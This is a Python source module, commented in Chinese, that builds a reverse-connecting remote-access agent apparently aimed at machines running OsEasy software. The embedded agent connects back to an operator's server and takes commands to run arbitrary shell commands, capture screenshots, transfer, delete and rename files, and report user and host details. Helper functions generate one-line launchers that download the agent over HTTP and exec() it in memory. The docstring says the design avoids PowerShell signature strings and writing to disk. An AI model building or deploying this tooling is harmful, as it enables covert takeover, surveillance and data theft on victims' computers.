# -*- coding: utf-8 -*-
"""Python 版 Agent：与 PowerShell 版同一行协议，只是目标端解释器换成 Python。

链路不变——仍然由本机 HTTP 分发脚本、9030 killallproc 拉起、目标端主动回连。
好处：不依赖 PowerShell 执行策略，脚本里没有 IEX/DownloadString 这类特征串；
代价：目标机 PATH 里要有 python（本模块支持 auto 探测 python / py -3 / python3）。

脚本通过 exec() 在内存执行，不落盘；仅用标准库，兼容 3.8。
"""
from __future__ import annotations

SRV_TOKEN = "__OE_SRV__"
PORT_TOKEN = "__OE_PORT__"

PY_INTERPS = ("auto", "python", "py -3", "python3")

# 注意：本模板用字符串替换注入参数，不用 % 格式化——脚本自身大量使用 %
AGENT_PY = r'''# -*- coding: utf-8 -*-
# OsEasy Agent (Python) - 反向会话，仅标准库
import base64
import os
import socket
import subprocess
import sys
import time

SRV = __OE_SRV__
PORT = __OE_PORT__
BUF = 49152
UP = 3072


def _send(sock, line):
    sock.sendall((line + "\n").encode("ascii"))


def _b64(text):
    if not isinstance(text, bytes):
        text = text.encode("utf-8", "replace")
    return base64.b64encode(text).decode("ascii")


def _unb64(text):
    return base64.b64decode(text).decode("utf-8", "replace")


def _blob(sock, tag, data):
    b = base64.b64encode(data).decode("ascii")
    _send(sock, "%sB %d" % (tag, len(b)))
    for i in range(0, len(b), 4096):
        _send(sock, b[i:i + 4096])
    _send(sock, tag + "E")


def _err(sock, text):
    _send(sock, "ERR " + _b64(str(text)))


def _ticks(path):
    try:
        return int((os.stat(path).st_mtime + 11644473600) * 10000000)
    except OSError:
        return 0


def _isdir(path):
    try:
        return os.path.isdir(path)
    except OSError:
        return False


def _shot_png():
    """Windows 下用 GDI 抓全屏并存成 PNG（标准库 zlib + ctypes）。"""
    if os.name != "nt":
        raise RuntimeError("shot unsupported on this platform")
    import ctypes
    import struct
    import zlib
    user32 = ctypes.windll.user32
    gdi32 = ctypes.windll.gdi32
    user32.SetProcessDPIAware()
    w = user32.GetSystemMetrics(0)
    h = user32.GetSystemMetrics(1)
    hdesk = user32.GetDC(0)
    memdc = gdi32.CreateCompatibleDC(ctypes.c_void_p(hdesk))
    bmp = gdi32.CreateCompatibleBitmap(ctypes.c_void_p(hdesk), w, h)
    old = gdi32.SelectObject(ctypes.c_void_p(memdc), ctypes.c_void_p(bmp))
    gdi32.BitBlt(ctypes.c_void_p(memdc), 0, 0, w, h,
                 ctypes.c_void_p(hdesk), 0, 0, 0x00CC0020)

    class BMIH(ctypes.Structure):
        _fields_ = [("biSize", ctypes.c_uint32), ("biWidth", ctypes.c_int32),
                    ("biHeight", ctypes.c_int32), ("biPlanes", ctypes.c_uint16),
                    ("biBitCount", ctypes.c_uint16), ("biCompression", ctypes.c_uint32),
                    ("biSizeImage", ctypes.c_uint32), ("biXPelsPerMeter", ctypes.c_int32),
                    ("biYPelsPerMeter", ctypes.c_int32), ("biClrUsed", ctypes.c_uint32),
                    ("biClrImportant", ctypes.c_uint32)]

    bi = BMIH()
    bi.biSize = ctypes.sizeof(BMIH)
    bi.biWidth = w
    bi.biHeight = -h
    bi.biPlanes = 1
    bi.biBitCount = 32
    bi.biCompression = 0
    buf = ctypes.create_string_buffer(w * h * 4)
    gdi32.GetDIBits(ctypes.c_void_p(memdc), ctypes.c_void_p(bmp), 0, h, buf,
                    ctypes.byref(bi), 0)
    gdi32.SelectObject(ctypes.c_void_p(memdc), ctypes.c_void_p(old))
    gdi32.DeleteObject(ctypes.c_void_p(bmp))
    gdi32.DeleteDC(ctypes.c_void_p(memdc))
    user32.ReleaseDC(0, ctypes.c_void_p(hdesk))

    raw = bytearray(buf.raw[:w * h * 4])
    raw[0::4], raw[2::4] = raw[2::4], raw[0::4]      # BGRA -> RGBA
    rows = []
    stride = w * 4
    for y in range(h):
        rows.append(b"\x00" + bytes(raw[y * stride:(y + 1) * stride]))
    payload = b"".join(rows)

    def chunk(tag, data):
        return (struct.pack(">I", len(data)) + tag + data
                + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF))

    ihdr = struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0)
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", ihdr)
            + chunk(b"IDAT", zlib.compress(payload, 6)) + chunk(b"IEND", b""))


def _exec(cmd):
    try:
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT)
        try:
            out = proc.communicate(timeout=120)[0]
        except subprocess.TimeoutExpired:
            proc.kill()
            out = proc.communicate()[0] + b"\r\n[timeout]"
    except Exception as exc:
        out = ("exec failed: " + str(exc)).encode("utf-8", "replace")
    return out or b""


def _remote(path):
    return path


def main():
    sock = socket.create_connection((SRV, PORT), timeout=20)
    sock.settimeout(None)
    reader = sock.makefile("rb")
    user = os.environ.get("USERNAME") or os.environ.get("USER") or "?"
    host = os.environ.get("COMPUTERNAME") or socket.gethostname()
    sid = "1"
    if os.name == "nt":
        try:
            import ctypes
            pid = ctypes.c_ulong()
            ctypes.windll.kernel32.ProcessIdToSessionId(
                ctypes.windll.kernel32.GetCurrentProcessId(), ctypes.byref(pid))
            sid = str(pid.value)
        except Exception:
            pass
    _send(sock, "HELLO " + "%s|%s|%s" % (user, sid, host))

    while True:
        raw = reader.readline()
        if not raw:
            break
        line = raw.decode("utf-8", "replace").rstrip("\r\n")
        if not line.strip():
            continue
        parts = line.split(" ")
        cmd = parts[0]
        try:
            if cmd == "PING":
                _send(sock, "PONG " + time.strftime("%Y-%m-%dT%H:%M:%S"))
            elif cmd == "INFO":
                info = [user, sid, host, "%s %s" % (sys.platform, sys.version.split()[0])]
                _send(sock, "INFO " + _b64("|".join(info)))
            elif cmd == "PWD":
                _send(sock, "PWD " + _b64(os.getcwd()))
            elif cmd == "STAT":
                path = _remote(_unb64(parts[1]))
                if not os.path.exists(path):
                    _err(sock, "not found: " + path)
                else:
                    size = 0 if _isdir(path) else os.path.getsize(path)
                    typ = "D" if _isdir(path) else "F"
                    _send(sock, "STAT %s|%d|%d|%s"
                          % (_b64(os.path.abspath(path)), size, _ticks(path), typ))
            elif cmd == "LS":
                path = _remote(_unb64(parts[1]))
                if not _isdir(path):
                    _err(sock, "not a directory: " + path)
                else:
                    names = os.listdir(path)
                    _send(sock, "LSB %d" % len(names))
                    for name in names:
                        full = os.path.join(path, name)
                        typ = "D" if _isdir(full) else "F"
                        size = 0 if typ == "D" else os.path.getsize(full)
                        _send(sock, "E %s|%d|%d|%s"
                              % (_b64(name), size, _ticks(full), typ))
                    _send(sock, "LSE")
            elif cmd == "GETB":
                path = _remote(_unb64(parts[1]))
                off = int(parts[2])
                length = int(parts[3])
                with open(path, "rb") as fh:
                    fh.seek(off)
                    _blob(sock, "DB", fh.read(length))
            elif cmd == "PUTB":
                path = _remote(_unb64(parts[1]))
                _send(sock, "READY")
                got = 0
                parent = os.path.dirname(path)
                if parent and not os.path.isdir(parent):
                    os.makedirs(parent, exist_ok=True)
                with open(path, "wb") as fh:
                    while True:
                        raw2 = reader.readline()
                        if not raw2:
                            break
                        body = raw2.decode("ascii", "replace").rstrip("\r\n")
                        if body == "DONE":
                            break
                        data = base64.b64decode(body)
                        fh.write(data)
                        got += len(data)
                _send(sock, "PUTOK %d" % got)
            elif cmd == "SHOT":
                try:
                    _blob(sock, "SHOT", _shot_png())
                except Exception as exc:
                    _err(sock, "shot failed: " + str(exc))
            elif cmd == "EXEC":
                _blob(sock, "XB", _exec(_unb64(parts[1])))
            elif cmd == "MKDIR":
                os.makedirs(_remote(_unb64(parts[1])), exist_ok=True)
                _send(sock, "OK")
            elif cmd == "RM":
                path = _remote(_unb64(parts[1]))
                if _isdir(path):
                    import shutil
                    shutil.rmtree(path, ignore_errors=True)
                elif os.path.exists(path):
                    os.remove(path)
                _send(sock, "OK")
            elif cmd == "REN":
                os.replace(_remote(_unb64(parts[1])), _remote(_unb64(parts[2])))
                _send(sock, "OK")
            elif cmd == "CP":
                src = _remote(_unb64(parts[1]))
                dst = _remote(_unb64(parts[2]))
                import shutil
                if _isdir(src):
                    shutil.copytree(src, dst)
                else:
                    shutil.copyfile(src, dst)
                _send(sock, "OK")
            elif cmd == "BYE":
                break
            else:
                _err(sock, "unknown command: " + cmd)
        except Exception as exc:
            try:
                _err(sock, "%s: %s" % (type(exc).__name__, exc))
            except Exception:
                break
    try:
        sock.close()
    except Exception:
        pass


try:
    main()
except Exception:
    pass
'''


def build_py_script(srv, port):
    """把回连地址/端口注入 Python 版脚本，返回字节。"""
    text = AGENT_PY.replace(SRV_TOKEN, repr(str(srv))).replace(PORT_TOKEN, str(int(port)))
    return text.encode("utf-8")


def _py_code(url):
    return ("import urllib.request;exec(urllib.request.urlopen(%r).read())" % url)


def build_py_cmd3(http_host, http_port, interp="auto", path="/agent.py"):
    """构造在目标机拉起 Python 版 Agent 的 cmd3（单行，适配 kill3.bat）。

    interp=auto 时依次尝试 python / py -3 / python3，命中即执行。
    """
    url = "http://%s:%d%s" % (http_host, int(http_port), path)
    code = _py_code(url)
    if interp and interp != "auto":
        return '%s -c "%s"' % (interp, code)
    return " || ".join('%s -c "%s"' % (exe, code)
                       for exe in ("python", "py -3", "python3"))


def build_py_launcher(http_host, http_port, path="/agent.py"):
    """便于排查的等价命令行（与 cmd3 一致，不带 shell 兜底）。"""
    return '%s -c "%s"' % ("python", _py_code("http://%s:%d%s"
                                             % (http_host, int(http_port), path)))
